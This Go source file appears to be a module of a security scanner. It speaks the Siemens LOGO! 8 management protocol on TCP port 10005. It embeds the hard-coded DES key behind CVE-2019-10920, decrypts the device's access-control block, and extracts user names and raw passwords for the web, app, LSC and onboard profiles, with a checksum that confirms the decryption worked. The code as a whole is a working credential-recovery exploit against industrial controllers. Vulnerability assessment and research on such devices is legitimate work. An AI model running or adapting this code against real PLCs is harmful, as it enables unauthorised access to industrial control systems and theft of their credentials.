// Package logo speaks LOGO!Soft Comfort's TCP/10005 protocol to Siemens LOGO! 8
// (0BA8) base modules, re-implemented from the client's request/response frames.
// The scanner uses the read-only request builder and framed exchange; the
// active "check logo-recover" additionally decrypts the access-control block.
package logo

import (
	"bytes"
	"crypto/des"
	"encoding/binary"
	"fmt"
	"io"
	"net"
	"strings"
	"time"
)

// Port is the LOGO!Soft Comfort management port.
const Port = 10005

// binKey is the project-file key hard-coded in LOGO!Soft Comfort
// (LogoMath.keyForBinFile). The same key decrypts every device's access-control
// and program blocks, which is the core of CVE-2019-10920.
var binKey = []byte{0x13, 0x29, 0x26, 0x8c, 0x0a, 0xde, 0x72, 0x41}

// BuildRequest frames one command in the TcpLogo8 request layout: a 4-byte
// header carrying the signature, total length and request flags, eight reserved
// bytes, a 12-byte command name, and a 4-byte request-timeout field, followed by
// any parameters.
func BuildRequest(cmd string, params []byte) []byte {
	name := make([]byte, 12)
	copy(name, cmd)
	length := uint32(28 + len(params))
	header := uint32(0x4B) | (length << 12) | (0b111 << 29)
	buf := make([]byte, 0, int(length))
	buf = binary.LittleEndian.AppendUint32(buf, header)
	buf = append(buf, make([]byte, 8)...)
	buf = append(buf, name...)
	buf = binary.LittleEndian.AppendUint32(buf, 10000) // request-timeout field (ms)
	return append(buf, params...)
}

// Exchange sends one command and returns the device result code (0 = OK) and the
// response payload. It frames the reply from its 16-byte header, so callers get
// exactly one command's bytes and the socket stays positioned for the next.
func Exchange(conn net.Conn, cmd string, params []byte, timeout time.Duration) (int32, []byte, error) {
	if err := conn.SetDeadline(time.Now().Add(timeout)); err != nil {
		return 0, nil, err
	}
	if _, err := conn.Write(BuildRequest(cmd, params)); err != nil {
		return 0, nil, err
	}
	head := make([]byte, 16)
	if _, err := io.ReadFull(conn, head); err != nil {
		return 0, nil, err
	}
	if head[0] != 0x4b {
		return 0, nil, fmt.Errorf("not a LOGO!Soft reply (signature %#x)", head[0])
	}
	h := binary.LittleEndian.Uint32(head)
	length := int((h >> 12) & 0x1FFF)
	result := int32(binary.LittleEndian.Uint32(head[12:]))
	if length < 16 || length > 16+8192 {
		return result, nil, fmt.Errorf("implausible reply length %d", length)
	}
	body := make([]byte, length-16)
	if _, err := io.ReadFull(conn, body); err != nil {
		return result, nil, err
	}
	return result, body, nil
}

// Decrypt reverses the single-DES/ECB layer LOGO!Soft applies to the profile and
// program blocks (LogoMath.symDecrypt). Triple-DES keyed K|K|K equals single DES,
// so one DES key reproduces the client's cipher.
func Decrypt(block []byte) ([]byte, error) {
	if len(block) == 0 || len(block)%8 != 0 {
		return nil, fmt.Errorf("block length %d is not a positive multiple of 8", len(block))
	}
	c, err := des.NewCipher(binKey)
	if err != nil {
		return nil, err
	}
	out := make([]byte, len(block))
	for i := 0; i < len(block); i += 8 {
		c.Decrypt(out[i:i+8], block[i:i+8])
	}
	return out, nil
}

// Account is one access-control profile recovered from the decrypted GetProfile
// block. Password is the raw bytes; callers decide whether to reveal or redact.
type Account struct {
	Profile  string // lsc, app, web, or onboard
	Allowed  bool   // the profile's access flag
	User     string // configured user name
	Password []byte
}

// profileSlots are the four 30-byte records in the 128-byte block
// (LogoUserProfilePanel): allow flag at [0], user at [3:19], password at [19:30].
var profileSlots = []struct {
	Name string
	Off  int
}{
	{"lsc", 4}, {"app", 34}, {"web", 64}, {"onboard", 94},
}

// Profiles parses the four access-control records from a decrypted 128-byte block.
func Profiles(plain []byte) []Account {
	var acc []Account
	for _, s := range profileSlots {
		if s.Off+30 > len(plain) {
			break
		}
		rec := plain[s.Off : s.Off+30]
		acc = append(acc, Account{
			Profile:  s.Name,
			Allowed:  rec[0] == 1,
			User:     printable(rec[3:19]),
			Password: trimNul(rec[19:30]),
		})
	}
	return acc
}

// ValidProfile reports whether a decrypted block's checksum matches, which
// confirms the decryption (and so the device generation) rather than yielding
// garbage from an unexpected cipher.
func ValidProfile(plain []byte) bool {
	if len(plain) < 126 {
		return false
	}
	var sum int
	for i := range 124 {
		sum += int(plain[i])
	}
	sum ^= 0xFFFF
	return plain[124] == byte(sum>>8) && plain[125] == byte(sum)
}

func trimNul(b []byte) []byte {
	if i := bytes.IndexByte(b, 0); i >= 0 {
		b = b[:i]
	}
	return append([]byte(nil), b...)
}

func printable(b []byte) string {
	return strings.Map(func(r rune) rune {
		if r >= 32 && r < 127 {
			return r
		}
		return -1
	}, string(b))
}
